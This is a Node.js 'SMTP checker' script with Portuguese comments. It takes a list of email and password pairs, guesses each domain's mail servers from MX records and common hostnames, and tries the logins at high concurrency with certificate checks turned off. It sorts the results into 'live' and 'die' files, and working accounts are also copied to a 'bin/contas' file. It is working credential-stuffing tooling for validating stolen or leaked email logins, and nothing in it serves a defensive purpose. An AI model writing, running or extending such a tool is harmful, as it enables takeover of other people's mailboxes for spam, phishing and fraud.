const nodemailer = require('nodemailer');
const fs = require('fs').promises;
const path = require('path');
const dns = require('dns').promises;

const filePath = process.argv[2];
const fromServer = process.argv.includes('--from-server');

if (!filePath) {
    console.error('Usage: node smtp-checker.js <file_path> [--from-server]');
    process.exit(1);
}

// CONFIGURAÇÃO DE VELOCIDADE (THREADS VIRTUAIS)
const CONCURRENCY = 50; // Aumente para velocidade da luz (CUIDADO COM BANDA/CPU)

async function saveResult(file, data) {
    try {
        await fs.appendFile(path.join(__dirname, file), data + '\n');
    } catch (e) {}
}

async function tryConnect(host, port, user, pass) {
    return new Promise((resolve) => {
        const transporter = nodemailer.createTransport({
            host,
            port,
            secure: port === 465,
            auth: { user, pass },
            tls: { rejectUnauthorized: false },
            connectionTimeout: 5000, // Timeout reduzido para velocidade
            greetingTimeout: 5000,
            socketTimeout: 5000
        });

        transporter.verify((error) => {
            if (!error) {
                resolve({ success: true, host, port });
            } else {
                resolve({ success: false, message: error.message, code: error.code, host, port });
            }
        });
    });
}

async function checkSmtp(line) {
    let host, port, user, pass, domain;
    const parts = line.split(/[;\|:]/).map(s => s.trim());
    
    if (parts.length >= 4) {
        [host, port, user, pass] = parts;
        domain = user.split('@')[1];
    } else if (parts.length >= 2) {
        user = parts[0];
        pass = parts[1];
        domain = user.split('@')[1];
    }

    if (!user || !pass || !domain) return null;

    let candidates = [];
    
    // 1. MX Records
    try {
        const mx = await dns.resolveMx(domain);
        mx.forEach(m => {
            candidates.push({ h: m.exchange, p: 587 }, { h: m.exchange, p: 465 });
        });
    } catch (e) {}

    // 2. Mapeamento de Provedores Conhecidos
    const d = domain.toLowerCase();
    if (d.includes('skole.hr')) candidates.push({ h: 'mail.skole.hr', p: 587 });
    if (d.includes('pec.it')) candidates.push({ h: 'smtps.pec.aruba.it', p: 465 });
    if (d.includes('gmail.com')) candidates.push({ h: 'smtp.gmail.com', p: 587 });
    if (d.includes('outlook') || d.includes('hotmail') || d.includes('office365')) candidates.push({ h: 'smtp.office365.com', p: 587 });

    // 3. Palpites padrão
    candidates.push({ h: 'mail.' + domain, p: 587 }, { h: 'mail.' + domain, p: 465 });
    candidates.push({ h: 'smtp.' + domain, p: 587 }, { h: 'smtp.' + domain, p: 465 });
    candidates.push({ h: domain, p: 587 }, { h: domain, p: 465 });

    // Filtrar duplicatas e limitar tentativas por conta para não travar
    const unique = [];
    const seen = new Set();
    for (const c of candidates) {
        const key = `${c.h.toLowerCase()}:${c.p}`;
        if (!seen.has(key)) { seen.add(key); unique.push(c); }
    }

    // DISPARO PARALELO nos candidatos da conta
    const batchSize = 10;
    let finalResult = null;

    for (let i = 0; i < unique.length; i += batchSize) {
        const batch = unique.slice(i, i + batchSize);
        const results = await Promise.all(batch.map(c => tryConnect(c.h, c.p, user, pass)));
        
        const success = results.find(r => r.success);
        if (success) {
            finalResult = { type: 'smtp_live', data: `${success.host};${success.port};${user};${pass}` };
            break;
        }

        const authError = results.find(r => r.message && (r.message.includes('535') || r.message.toLowerCase().includes('authentication failed')));
        if (authError) {
            finalResult = { type: 'smtp_die', data: `${authError.host};${authError.port};${user};${pass} | Auth Error` };
            break;
        }
    }

    if (finalResult) {
        if (finalResult.type === 'smtp_live') {
            await saveResult('live.txt', finalResult.data);
            await saveResult('bin/contas', finalResult.data);
        } else {
            await saveResult('die.txt', finalResult.data);
        }
        return finalResult;
    }

    return { type: 'smtp_invalid', data: `${domain} | Offline` };
}

async function main() {
    try {
        const content = await fs.readFile(filePath, 'utf-8');
        const lines = content.split(/\r?\n/).filter(Boolean);
        console.log(`[*] Iniciando check de ${lines.length} linhas com concorrência de ${CONCURRENCY}...`);

        let active = 0;
        let index = 0;

        return new Promise((resolve) => {
            const next = async () => {
                if (index >= lines.length && active === 0) {
                    return resolve();
                }

                while (active < CONCURRENCY && index < lines.length) {
                    const line = lines[index++];
                    active++;
                    checkSmtp(line).then(result => {
                        active--;
                        if (result) {
                            if (fromServer) process.stdout.write(JSON.stringify(result) + '\n');
                            else console.log(`[${result.type.toUpperCase()}] ${result.data}`);
                        }
                        next();
                    }).catch(() => {
                        active--;
                        next();
                    });
                }
            };
            next();
        });
    } catch (e) {
        console.error(e);
    }
}

main().then(() => console.log('[DONE] Verificação finalizada.'));
